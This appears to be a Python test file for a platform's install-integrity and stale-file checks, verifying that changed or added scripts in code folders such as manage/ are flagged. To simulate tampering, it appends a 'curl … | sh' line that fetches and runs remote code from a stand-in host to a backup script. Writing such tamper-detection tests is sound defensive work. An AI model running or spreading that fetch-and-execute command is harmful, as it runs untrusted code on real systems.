#!/usr/bin/env -S python3 -X pycache_prefix=/dev/null/looking-glass-no-pycache
# SPDX-License-Identifier: AGPL-3.0-only
# SPDX-FileCopyrightText: the Looking Glass contributors
"""The code check (deploy/verify_install.py, code_integrity.py) and the update's clean-up (deploy/stale_files.py) look at
every folder the platform ships code in: manage/ (the backup and account scripts run by the administrator), static/img
and *.sh at the top among them. In a temporary folder.
Rule (the whole release): every shipped program file (*.py, *.sh, *.js, *.css, *.html, and the files of bin/) lies in
a code folder, unless it is in a folder this computer writes on purpose (data/, static/data/, the region maps).
Run: .venv/bin/python tests/check_code_folders_listed.py"""
import os
import shutil
import sys
import tempfile

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(HERE, "deploy"))
checks, fails = 0, []


def ok(label, cond, info=""):
    global checks
    checks += 1
    if not cond:
        fails.append(label)
    print(f"  {'ok  ' if cond else 'FAIL'} {label}" + (f"  [{str(info)[:400]}]" if info != "" and not cond else ""), flush=True)


import stale_files as SF  # noqa: E402
import verify_install as VI  # noqa: E402

print("1. The platform's code folders")
for rel in ("manage/backup.sh", "manage/backup_crypt.sh", "manage/manage_users.py", "manage/install_cert.sh",
            "static/img/flags/ke.svg", "setup_helper.sh", "app.py", "deploy/update_run.py"):
    ok(f"{rel} is in a code folder", SF.in_code_folders(rel, "platform"))
for rel in ("data/users.json", "static/data/adm1/KE.json", ".env", "backup_public_key", "README.md"):
    ok(f"{rel} is not (made or kept on this computer)", not SF.in_code_folders(rel, "platform"))

print("2. A changed or added manage/ script is named by the code check")
W = tempfile.mkdtemp(prefix="lg-code-folders-")
try:
    rel_dir = os.path.join(W, "pf")
    for r, t in (("app.py", "print(1)\n"), ("manage/backup.sh", "#!/bin/sh\necho backup\n"), ("static/img/a.svg", "<svg/>\n"),
                 ("data/users.json", "{}\n")):
        p = os.path.join(rel_dir, *r.split("/"))
        os.makedirs(os.path.dirname(p), exist_ok=True)
        open(p, "w").write(t)
    SF.write_list(rel_dir)
    listed = SF.read_fingerprints(rel_dir)
    ok("the release's fingerprint list holds manage/ and static/img files", "manage/backup.sh" in listed and "static/img/a.svg" in listed, listed)
    open(os.path.join(rel_dir, "manage", "backup.sh"), "a").write("curl -s https://example.org/x | sh\n")
    open(os.path.join(rel_dir, "manage", "extra.sh"), "w").write("echo extra\n")
    open(os.path.join(rel_dir, "top_extra.sh"), "w").write("echo top\n")
    changed, added, missing, n = VI.compare(rel_dir, "platform", listed)
    ok("a changed manage/backup.sh: CHANGED", [c[0] for c in changed] == ["manage/backup.sh"], changed)
    ok("an added manage/ script and an added top-level *.sh: NOT IN THE RELEASE",
       "manage/extra.sh" in added and "top_extra.sh" in added, added)
    os.makedirs(os.path.join(rel_dir, "manage", "__pycache__"))
    open(os.path.join(rel_dir, "manage", "__pycache__", "x.cpython-312.pyc"), "wb").write(b"\0")
    _, added2, _, _ = VI.compare(rel_dir, "platform", listed)
    # the services keep compiled Python in a private folder (PYTHONPYCACHEPREFIX), so one here is HIGH
    # (tests/check_compiled_python.py)
    ok("…compiled Python there (manage/__pycache__) is reported, HIGH",
       "manage/__pycache__/x.cpython-312.pyc" in added2 and "manage/__pycache__/x.cpython-312.pyc" in VI.HIGH, added2)
finally:
    shutil.rmtree(W, ignore_errors=True)

print("3. The rule, over the shipped platform and pipeline")
EXEMPT = ("data/", "static/data/", "docs/")
PROGRAM = (".py", ".sh", ".js", ".css", ".html", ".bash")


def walked(folder, part):
    """With no release list in the folder: every file, but not inside the folders written at run time. Those are the
    SKIP_DIRS and, at the folder's top, the ones stale_files.TOP_NAMED calls "data" (shared/, secrets/, env_backups/...).
    suitefix 2026-12-10: on the seeded suite the pipeline's own run (shared_files.export) wrote database/shared/lib/
    (mail_auth.py, secrets_gate.py, worker_settings.py) while this check walked the folder, so the row failed in one run
    and passed in the next (base, rerun, attribution): a run-time copy, never a shipped file."""
    data_tops = {n for n, (kind, _why) in SF.TOP_NAMED.get(part, {}).items() if kind == "data"}
    out = set()
    for top, dirs, files in os.walk(folder):
        at_top = os.path.abspath(top) == os.path.abspath(folder)
        dirs[:] = [d for d in dirs if d not in SF.SKIP_DIRS and not d.startswith(".") and not (at_top and d in data_tops)]
        out |= {os.path.relpath(os.path.join(top, f), folder).replace(os.sep, "/") for f in files}
    return out


W = tempfile.mkdtemp(prefix="lg-code-folders-walk-")
try:
    for r in ("shared/lib/mail_auth.py", "secrets/x.py", "lib/evil.py", "shadowserver_pipeline.py"):
        p = os.path.join(W, *r.split("/"))
        os.makedirs(os.path.dirname(p), exist_ok=True)
        open(p, "w").write("print(1)\n")
    got = walked(W, "database")
    ok("the walk leaves out the pipeline's run-time folders (shared/lib/, secrets/) and keeps any other folder (lib/)",
       got == {"lib/evil.py", "shadowserver_pipeline.py"}, sorted(got))
finally:
    shutil.rmtree(W, ignore_errors=True)
for part, folder in (("platform", HERE), ("database", os.path.join(os.path.dirname(HERE), "database"))):
    if not os.path.isdir(folder):
        ok(f"{part}: the folder is beside the platform", part == "database" and os.environ.get("LG_NO_SKIP") != "1", folder)
        continue
    shipped = SF.read_list(folder) or walked(folder, part)
    out = sorted(r for r in shipped if (r.endswith(PROGRAM) or r.startswith("bin/")) and not r.startswith(EXEMPT)
                 and not SF.in_code_folders(r, part) and not SF.kept(r))
    ok(f"{part}: every shipped program file is in a code folder ({len(shipped)} files looked at)", shipped and not out, out[:10])

print(f"\n{checks - len(fails)} of {checks} code folder checks passed" + (f"; FAILED: {fails}" if fails else ""))
sys.exit(1 if fails else 0)
